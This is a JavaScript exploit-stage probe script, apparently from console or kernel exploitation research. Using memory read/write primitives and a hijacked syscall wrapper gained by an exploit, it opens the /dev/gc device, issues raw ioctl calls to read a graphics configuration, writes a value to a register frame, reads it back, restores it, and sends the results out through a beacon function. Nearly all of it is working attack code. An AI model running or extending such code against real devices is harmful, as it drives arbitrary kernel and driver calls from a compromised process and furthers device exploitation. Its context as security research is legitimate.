// probe288 — compact P9: frame-open raw config write + read-back + restore.
// Whole test in 3 rounds to keep the load footprint small (the exploit's
// CAL/stage setup is heap-layout sensitive to the POC script's parse size).
// R0: open("/dev/gc")
// R1: [0x40108129 read orig] [0xc0488131 frame write 0x2278=0xAB] [0x40108129 read back]
// R2: 0x80048128 restore original
globalThis.POC_ROUNDS = 3;
globalThis.POC_QUIET = false;
const READ = 0x40108129, WRITE = 0x80048128, FRAME = 0xc0488131;
let gpath, ro1, ro2, gw, gf, gfd = -1, oA = 0, oS = 0, fA = 0, fS = 0, rr = [], ee = [];
function gstr(t) { const p = malloc(t.length + 1); for (let i = 0; i < t.length; i++) write8(p + i, t.charCodeAt(i) & 0xff); write8(p + t.length, 0); return p; }
function gprev(i) { const v = globalThis.POC_PREV; if (!v || v[i] === null || v[i] === undefined) return null; return BigInt.asIntN(64, v[i]); }
function gerr(p) { if (p === null || p <= 0n) return -1; try { return read_uint32(read_memory(Number(p), 4, 'E'), 0); } catch (x) { return -3; } }
function g64(a) { const b = native_context.stage.backing; return BigInt(stage_view.getUint32(a - b, true)) | (BigInt(stage_view.getUint32(a - b + 4, true)) << 32n); }
function g32(a) { const b = native_context.stage.backing; return stage_view.getUint32(a - b, true) >>> 0; }
function poc_prepare() {
  gpath = gstr('/dev/gc'); ro1 = malloc(0x10); ro2 = malloc(0x10); gw = malloc(0x10); gf = malloc(0x48);
  for (let i = 0; i < 0x48; i++) write8(gf + i, 0);
  write32(gf + 0x30, 0x80000000); write32(gf + 0x34, 0x80000000); write32(gf + 0x38, 0xc0011000); write32(gf + 0x3c, 0);
  write32(gf + 0x04, 0xc0026800); write32(gf + 0x08, 0x278); write32(gf + 0x0c, 0xab);
  write32(gf + 0x10, 0xc0031000); write32(gf + 0x14, 0); write32(gf + 0x18, 0); write32(gf + 0x1c, 0);
  write32(gf + 0, 0); write32(gf + 0x44, 0);
  globalThis.PROBE_OUTPUTS = [];
}
function poc_run() {
  const t = native_context.targets, R = globalThis.POC_ROUND;
  if (R === 0) return [{ rax: 5, address: t.syscall_wrapper, args: [gpath, 2], tag: 'open' }, { address: t.errno_fn, args: [], tag: 'errno' }];
  if (R === 1) return [
    { rax: 54, address: t.syscall_wrapper, args: [gfd, READ, ro1], tag: 'read0' },
    { rax: 54, address: t.syscall_wrapper, args: [gfd, FRAME, gf], tag: 'frame' },
    { rax: 54, address: t.syscall_wrapper, args: [gfd, READ, ro2], tag: 'readF' },
    { address: t.errno_fn, args: [], tag: 'errno' }];
  write64(gw, oA); write32(gw + 8, oS); write32(gw + 0xc, 0);
  return [{ rax: 54, address: t.syscall_wrapper, args: [gfd, WRITE, gw], tag: 'restore' }, { address: t.errno_fn, args: [], tag: 'errno' }];
}
function poc_done() {
  const R = globalThis.POC_ROUND;
  if (R === 0) { const v = gprev(1); gfd = v === null ? -1 : Number(v); return false; }
  if (R === 1) {
    oA = g64(ro1); oS = g32(ro1 + 8); fA = g64(ro2); fS = g32(ro2 + 8);
    rr[0] = gprev(1) === null ? -2 : Number(gprev(1));
    rr[1] = gprev(2) === null ? -2 : Number(gprev(2));
    rr[2] = gprev(3) === null ? -2 : Number(gprev(3));
    ee[0] = gerr(gprev(4));
  } else {
    rr[3] = gprev(1) === null ? -2 : Number(gprev(1));
    ee[1] = gerr(gprev(2));
  }
  return R + 1 >= 3;
}
function poc_finish() {
  const h = (v) => '0x' + v.toString(16);
  beacon('P288', `fd=${gfd}|orig=${h(oA)}/${h(BigInt(oS))}` +
    `|read0=${rr[0]}/e${ee[0]}|frame=${rr[1]}|fra=${h(fA)}/${h(BigInt(fS))}|readF=${rr[2]}` +
    `|restore=${rr[3]}/e${ee[1]}`);
}
